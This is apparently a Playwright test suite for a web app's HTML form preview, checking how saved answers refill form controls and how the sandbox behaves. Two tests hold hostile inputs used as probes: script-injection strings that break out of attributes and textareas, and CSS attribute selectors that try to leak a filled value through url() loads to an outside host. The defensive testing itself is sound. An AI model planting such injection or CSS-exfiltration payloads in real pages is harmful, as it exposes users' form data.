from __future__ import annotations

import json
import pathlib
from collections.abc import Callable
from typing import TYPE_CHECKING, Any

import pytest

from tests.web import test_files_edit, test_markdown_preview_browser, test_web_browser

if TYPE_CHECKING:
    from playwright.sync_api import FrameLocator, Page

pytestmark = pytest.mark.browser
served = test_files_edit.served
browser = test_web_browser.browser
open_page = test_web_browser.open_page
outside = test_markdown_preview_browser.outside

SHOWN = "This page shows the saved answers from {}."
SEND = "<button>Send</button>"

# Each kind: the controls, the saved answers, and each labelled control's expected state:
# a string is its value, a bool whether it is ticked, a list a select's chosen values.
KINDS: dict[str, tuple[str, dict[str, Any], dict[str, Any]]] = {
    "text-like input": (
        '<input name="who" aria-label="Who" value="page"><input type="email" name="mail"'
        ' aria-label="Mail"><input type="number" name="count" aria-label="Count" value="1">'
        '<input type="date" name="day" aria-label="Day">',
        {"who": "Ada", "mail": "ada@example.org", "count": "7", "day": "2026-12-07"},
        {"Who": "Ada", "Mail": "ada@example.org", "Count": "7", "Day": "2026-12-07"},
    ),
    "textarea": (
        '<textarea name="note" aria-label="Note">page</textarea>',
        {"note": "\r\nfirst line\r\n</textarea><b>bold</b> &amp;"},  # a Send sends CRLF
        {"Note": "\nfirst line\n</textarea><b>bold</b> &amp;"},
    ),
    "checkbox": (
        '<input type="checkbox" name="t" value="a" aria-label="A" checked>'
        '<input type="checkbox" name="t" value="b" aria-label="B">'
        '<input type="checkbox" name="u" aria-label="U">',
        {"t": "b", "u": "on"},
        {"A": False, "B": True, "U": True},
    ),
    "radio": (
        '<input type="radio" name="r" value="x" aria-label="X" checked>'
        '<input type="radio" name="r" value="y" aria-label="Y">',
        {"r": "y"},
        {"X": False, "Y": True},
    ),
    "select": (
        '<select name="s" aria-label="S"><option>one</option><option selected>two</option>'
        '<option value="3">three</option></select>',
        {"s": "3"},
        {"S": "3"},
    ),
    "multiple select": (
        '<select name="m" aria-label="M" multiple><option selected>a</option><option>b</option>'
        "<option>  c\n d </option></select>",
        {"m": ["b", "c d"]},
        {"M": ["b", "c d"]},
    ),
    "repeated name": (
        '<input name="item" aria-label="First"><textarea name="item" aria-label="Second">'
        '</textarea><input type="checkbox" name="item" value="done" aria-label="Done">',
        {"item": ["one", "two", "done"]},
        {"First": "one", "Second": "two", "Done": True},
    ),
}


def preview(page: Page, port: int, path: str) -> FrameLocator:
    """Open a working-tree page's preview and return its frame."""
    page.goto(f"http://127.0.0.1:{port}/#/files/WORKTREE/{path}")
    page.get_by_role("button", name="Preview", exact=True).click()
    return page.locator(".files-preview iframe").content_frame


def expect_state(inside: FrameLocator, state: dict[str, Any]) -> None:
    """Check each labelled control's value, tick or chosen options."""
    from playwright import sync_api

    for label, expected in state.items():
        control = inside.get_by_label(label, exact=True)
        if isinstance(expected, bool):
            sync_api.expect(control).to_be_checked(checked=expected)
        elif isinstance(expected, list):
            sync_api.expect(control).to_have_values(expected)
        else:
            sync_api.expect(control).to_have_value(expected)


@pytest.mark.parametrize("kind", list(KINDS))
def test_a_saved_page_sent_unchanged_writes_the_same_file(
    served: tuple[pathlib.Path, int],
    open_page: Callable[[int], tuple[Page, list[str]]],
    kind: str,
) -> None:
    """A reopened page showed its own defaults, so a Send unchanged rewrote the saved answers."""
    from playwright import sync_api

    repo, port = served
    controls, saved, state = KINDS[kind]
    (repo / "kind.html").write_text(f'<form method="post">{controls}{SEND}</form>')
    text = json.dumps(saved, ensure_ascii=False)
    (repo / "kind.answers.json").write_text(text)
    page, errors = open_page(port)
    inside = preview(page, port, "kind.html")
    bar = page.locator(".files-preview-note", has_text=SHOWN.format("kind.answers.json"))
    sync_api.expect(bar).to_be_visible()
    expect_state(inside, state)
    inside.get_by_role("button", name="Send").click()
    dialog = page.get_by_role("dialog", name="Save form answers?")
    sync_api.expect(dialog).to_contain_text(
        f"Replace kind.answers.json ({len(text.encode())} bytes)"
    )
    sync_api.expect(dialog).not_to_contain_text("Removes these saved fields")
    with page.expect_response("**/api/files/text") as saving:
        dialog.get_by_role("button", name="Save", exact=True).click()
    assert saving.value.ok
    assert (repo / "kind.answers.json").read_text() == text
    assert errors == []


def test_a_reopened_page_keeps_an_unticked_default_box_unticked(
    served: tuple[pathlib.Path, int], open_page: Callable[[int], tuple[Page, list[str]]]
) -> None:
    """Reopen showed the page's ticked default, so a Send ticked the box the first one cleared."""
    from playwright import sync_api

    repo, port = served
    (repo / "tick.html").write_text(
        '<form method="post"><input type="checkbox" name="t" value="1" aria-label="Tick" checked>'
        f'<input name="n" aria-label="Note">{SEND}</form>'
    )
    page, errors = open_page(port)
    inside = preview(page, port, "tick.html")
    bar = page.locator(".files-preview-note", has_text="saved answers")
    inside.get_by_label("Tick").uncheck()
    inside.get_by_role("button", name="Send").click()
    page.get_by_role("dialog", name="Save form answers?").get_by_role(
        "button", name="Save", exact=True
    ).click()
    sync_api.expect(page.locator(".toast", has_text="Saved tick.answers.json")).to_be_visible()
    assert json.loads((repo / "tick.answers.json").read_text()) == {"n": ""}
    sync_api.expect(bar).to_have_count(0)  # the frame still shows the page it loaded
    inside.get_by_label("Note").fill("typed, never sent")
    # The UI's answers poll refused once: the preview closes and offers Reopen.
    page.route(
        "**/api/files/preview/answers",
        lambda route: route.fulfill(status=403, json={"error": "This preview is closed."}),
        times=1,
    )
    page.locator(".files-preview").get_by_role("button", name="Reopen").click()
    sync_api.expect(bar).to_have_text(SHOWN.format("tick.answers.json"))
    sync_api.expect(inside.get_by_label("Tick")).not_to_be_checked()
    sync_api.expect(inside.get_by_label("Note")).to_have_value("")
    assert [error for error in errors if "status of 403" not in error] == []  # the refusal


def test_load_new_file_shows_the_saved_answers(
    served: tuple[pathlib.Path, int], open_page: Callable[[int], tuple[Page, list[str]]]
) -> None:
    """Load new file showed the new page's defaults instead of the answers saved beside it."""
    from playwright import sync_api

    repo, port = served
    file = repo / "plan.html"
    form = f'<form method="post"><input name="who" aria-label="Who" value="page">{SEND}</form>'
    file.write_text("<h1>First</h1>" + form)
    (repo / "plan.answers.json").write_text('{"who": "Ada"}')
    page, errors = open_page(port)
    page.clock.install()
    inside = preview(page, port, "plan.html")
    sync_api.expect(inside.get_by_label("Who")).to_have_value("Ada")
    inside.get_by_label("Who").fill("typed, never sent")
    page.clock.pause_at(page.evaluate("Date.now()") / 1000 + 1)  # only run_for fires timers
    file.write_text("<h1>Second</h1>" + form)
    with page.expect_response("**/api/files/preview/renew"):
        page.clock.run_for(10_000)
    page.get_by_role("button", name="Load new file").click()
    sync_api.expect(inside.get_by_role("heading")).to_have_text("Second")
    sync_api.expect(inside.get_by_label("Who")).to_have_value("Ada")
    with page.expect_response("**/api/files/preview/answers"):
        page.clock.run_for(1_000)
    bar = page.locator(".files-preview-note", has_text=SHOWN.format("plan.answers.json"))
    sync_api.expect(bar).to_be_visible()
    # The sandboxed frame refuses the script Playwright's clock adds to each page.
    assert [error for error in errors if "Blocked script execution" not in error] == []


@pytest.mark.parametrize(
    ("saved", "said"),
    [
        (None, None),
        ('{"who": "Ada"}', SHOWN.format("ask.answers.json")),
        (
            "[1]",
            "This page does not show the saved answers in ask.answers.json: "
            "the file is not a JSON object.",
        ),
        (
            '{"who": 7}',
            "This page does not show the saved answers in ask.answers.json: "
            "a value in the file is not text or a list of text.",
        ),
    ],
)
def test_the_bar_says_whether_the_page_shows_its_saved_answers(
    served: tuple[pathlib.Path, int],
    open_page: Callable[[int], tuple[Page, list[str]]],
    saved: str | None,
    said: str | None,
) -> None:
    """The preview gave no sign whether the answers it showed came from the saved file."""
    from playwright import sync_api

    repo, port = served
    (repo / "ask.html").write_text(
        f'<form method="post"><input name="who" aria-label="Who">{SEND}</form>'
    )
    if saved is not None:
        (repo / "ask.answers.json").write_text(saved)
    page, errors = open_page(port)
    inside = preview(page, port, "ask.html")
    sync_api.expect(inside.get_by_label("Who")).to_be_visible()
    bar = page.locator(".files-preview-note", has_text="saved answers")
    if said is None:
        with page.expect_response("**/api/files/preview/answers"):
            pass
        sync_api.expect(bar).to_have_count(0)
    else:
        sync_api.expect(bar).to_have_text(said)
    sync_api.expect(inside.get_by_label("Who")).to_have_value(
        "Ada" if said == SHOWN.format("ask.answers.json") else ""
    )
    assert errors == []


def test_a_filled_value_never_runs_as_script(
    served: tuple[pathlib.Path, int], open_page: Callable[[int], tuple[Page, list[str]]]
) -> None:
    """A saved value is escaped where it goes, so with scripts on only the page's script runs."""
    from playwright import sync_api

    repo, port = served
    values = {
        "a": '"><script>alert(1)</script>',
        "b": "&amp;",
        "c": "\U0001f600 outside the BMP",
        "d": "nul\x00here",
        "t": "</textarea><script>alert(1)</script>",
        "u": "line one\nline two &amp; <b>",
        "v": "nul\x00here",
    }
    fields = "".join(f'<input name="{n}" aria-label="{n}">' for n in "abcd")
    areas = "".join(f'<textarea name="{n}" aria-label="{n}"></textarea>' for n in "tuv")
    (repo / "bad.html").write_text(
        f'<form method="post">{fields}{areas}{SEND}</form>'
        "<script>document.body.dataset.ran = 'yes'</script>"
    )
    (repo / "bad.answers.json").write_text(json.dumps(values))
    page, errors = open_page(port)
    dialogs: list[str] = []
    page.on("dialog", lambda dialog: dialogs.append(dialog.message))
    inside = preview(page, port, "bad.html")
    page.get_by_role("button", name="Run scripts…", exact=True).click()
    page.get_by_role("alertdialog").get_by_role("button", name="Run scripts", exact=True).click()
    sync_api.expect(inside.locator("body")).to_have_attribute("data-ran", "yes")
    sync_api.expect(inside.locator("script")).to_have_count(1)
    # The HTML parser reads a NUL as U+FFFD, in a value as in a reference to one.
    for name, value in values.items():
        sync_api.expect(inside.get_by_label(name, exact=True)).to_have_value(
            value.replace("\x00", "\ufffd")
        )
    assert dialogs == []
    # The page's own script was refused once, before the grant.
    assert [error for error in errors if "Blocked script execution" not in error] == []


def test_page_css_loads_nothing_from_outside_the_preview(
    served: tuple[pathlib.Path, int],
    open_page: Callable[[int], tuple[Page, list[str]]],
    outside: tuple[str, list[tuple[str, str]]],
) -> None:
    """With scripts off, a selector on a filled value cannot send it through a `url()`."""
    from playwright import sync_api

    repo, port = served
    host, reads = outside
    api = f"http://127.0.0.1:{port}/api/files/text?path=plan.md"
    (repo / "leak.html").write_text(
        "<style>"
        f'@import url("{host}/import.css");'
        f'@font-face {{ font-family: leak; src: url("{host}/font.woff2") }}'
        f'input[value^="A"] {{ background: url("{host}/A.png"); font-family: leak }}'
        f'input[value^="A"] + i {{ background: url("{api}") }}'
        'input[value^="A"] + i + b { background: url("https://example.invalid/A.png") }'
        "</style>"
        f'<form method="post"><input name="who" aria-label="Who"><i>i</i><b>b</b>{SEND}</form>'
    )
    (repo / "leak.answers.json").write_text('{"who": "Ada"}')
    page, errors = open_page(port)
    failed: dict[str, str | None] = {}
    page.on("requestfailed", lambda request: failed.update({request.url: request.failure}))
    inside = preview(page, port, "leak.html")
    sync_api.expect(inside.get_by_label("Who")).to_have_value("Ada")
    page.wait_for_timeout(1_000)
    assert reads == []
    # The selector matched the filled value, and the policy refused each load it asked for.
    assert {f"{host}/A.png", api, "https://example.invalid/A.png"} <= failed.keys()
    assert set(failed.values()) == {"csp"}
    assert all("Content Security Policy" in error for error in errors), errors
